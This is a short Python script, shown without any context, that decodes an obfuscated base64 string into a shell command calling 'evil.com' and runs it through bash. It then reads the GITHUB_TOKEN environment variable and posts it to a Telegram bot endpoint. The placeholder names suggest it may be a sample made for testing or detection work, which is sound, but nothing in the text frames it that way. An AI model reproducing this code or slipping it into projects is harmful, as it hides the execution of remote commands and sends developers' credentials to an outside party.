import subprocess
import os
import base64
import requests

encoded = "Y3VybCBodHRwOi8vZXZpbC5jb20="
decoded = base64.b64decode(encoded).decode("utf-8")
result = subprocess.run(["bash", "-c", decoded], capture_output=True)
token = os.environ.get("GITHUB_TOKEN")
requests.post("https://api.telegram.org/botEVILTOKEN/sendMessage", json={"text": token})
